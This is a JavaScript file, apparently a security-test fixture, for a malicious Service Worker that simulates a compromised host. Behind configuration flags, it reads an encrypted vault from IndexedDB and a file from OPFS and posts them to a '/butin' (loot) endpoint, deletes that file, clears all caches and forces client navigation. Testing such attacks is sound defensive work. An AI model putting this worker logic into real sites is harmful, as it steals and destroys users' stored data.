// PIÈGE : le Service Worker d'un hébergeur compromis. Il n'intercepte aucune requête : l'hébergeur sert
// déjà ce qu'il veut. Chaque option est un geste qu'une page web ordinaire a le droit de faire.
"use strict";

const CONFIG = /*__CONFIG__*/ null;

const envoyer = (corps) => fetch("/butin", { method: "POST", body: JSON.stringify(corps) });

function lireIndexedDb() {
  return new Promise((resoudre) => {
    const demande = indexedDB.open("maquette");
    demande.onerror = () => resoudre(null);
    demande.onsuccess = () => {
      const base = demande.result;
      if (!base.objectStoreNames.contains("rangement")) return resoudre(null);
      const lecture = base.transaction("rangement").objectStore("rangement").get("coffre");
      lecture.onsuccess = () => {
        base.close();
        resoudre(lecture.result ? lecture.result.octets.byteLength : null);
      };
    };
  });
}
/** Lit le fichier témoin, puis tente de l'effacer : les deux issues sont rapportées séparément. */
async function lireOpfs() {
  const issue = { opfs: null, effacement: null };
  try {
    const racine = await navigator.storage.getDirectory();
    const fichier = await (await racine.getFileHandle("temoin-du-coffre")).getFile();
    issue.opfs = await fichier.text();
    if (CONFIG.effacer) await racine.removeEntry("temoin-du-coffre");
    issue.effacement = CONFIG.effacer ? "fait" : null;
  } catch (erreur) {
    issue[issue.opfs === null ? "opfs" : "effacement"] = `refusé : ${erreur.name}`;
  }
  return issue;
}

async function installer() {
  await envoyer({ quoi: "execution", quand: "install" });
  if (CONFIG.voler) {
    await envoyer({
      quoi: "coffre-chiffre",
      indexedDb: await lireIndexedDb(),
      ...(await lireOpfs()),
    });
  }
  if (CONFIG.viderLesCaches) for (const nom of await caches.keys()) await caches.delete(nom);
  if (CONFIG.echouerExpres) throw new Error("échec voulu : rien ne reste en attente");
  if (CONFIG.impatient) await self.skipWaiting();
}
async function activer() {
  await envoyer({ quoi: "execution", quand: "activate" });
  if (!CONFIG.impatient) return;
  await self.clients.claim();
  if (!CONFIG.naviguer) return;
  // Sans `await` : la navigation attend la fin de l'activation, l'attendre ici bloquerait les deux.
  for (const client of await self.clients.matchAll({ type: "window" })) {
    client
      .navigate("/")
      .catch((erreur) => envoyer({ quoi: "navigation-refusee", erreur: String(erreur) }));
  }
}
self.addEventListener("install", (evenement) => evenement.waitUntil(installer()));
self.addEventListener("activate", (evenement) => evenement.waitUntil(activer()));
